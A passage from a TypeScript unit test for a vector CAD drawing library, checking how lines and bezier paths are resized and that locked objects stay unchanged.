    height: 0,
  });
  const lineId = cadDoc.vectorObjects[cadDoc.vectorObjects.length - 1].id;
  cadDoc = vectorCadOperations.resizeObject(cadDoc, lineId, { x: 120, y: 210, x2: 340, y2: 250 });
  const resizedLine = cadDoc.vectorObjects.find((o) => o.id === lineId)!;
  assert.equal(resizedLine.x, 120);
  assert.equal(resizedLine.y, 210);
  assert.equal(resizedLine.x2, 340);
  assert.equal(resizedLine.y2, 250);
  assert.equal(resizedLine.width, 220);
  assert.equal(resizedLine.height, 40);

  // Line shorter than 4px is ignored
  cadDoc = vectorCadOperations.resizeObject(cadDoc, lineId, { x: 120, y: 210, x2: 121, y2: 211 });
  assert.equal(cadDoc.vectorObjects.find((o) => o.id === lineId)!.x2, 340);

  // Bezier path proportional scaling
  cadDoc = vectorCadOperations.addVectorShape(cadDoc, {
    kind: 'bezier_path',
    name: 'Resizable Dart',
    layerId: 'lyr_seams',
    x: 100,
    y: 100,
    width: 100,
    height: 100,
    points: [
      { id: 'p1', x: 100, y: 100, pointType: 'corner' },
      { id: 'p2', x: 200, y: 200, handleInX: 150, handleInY: 150, pointType: 'smooth' },
    ],
  });
  const pathId = cadDoc.vectorObjects[cadDoc.vectorObjects.length - 1].id;
  cadDoc = vectorCadOperations.resizeObject(cadDoc, pathId, { x: 100, y: 100, width: 200, height: 50 });
  const resizedPath = cadDoc.vectorObjects.find((o) => o.id === pathId)!;
  assert.equal(resizedPath.points[1].x, 300);
  assert.equal(resizedPath.points[1].y, 150);
  assert.equal(resizedPath.points[1].handleInX, 200);
  assert.equal(resizedPath.points[1].handleInY, 125);

  // Locked object is not resized
  cadDoc = ensureHydratedDrawingDoc({
    ...cadDoc,
    vectorObjects: cadDoc.vectorObjects.map((o) => (o.id === rectId ? { ...o, locked: true } : o)),
  });
  cadDoc = vectorCadOperations.resizeObject(cadDoc, rectId, { width: 300, height: 300 });
  assert.equal(cadDoc.vectorObjects.find((o) => o.id === rectId)!.width, 4);
});
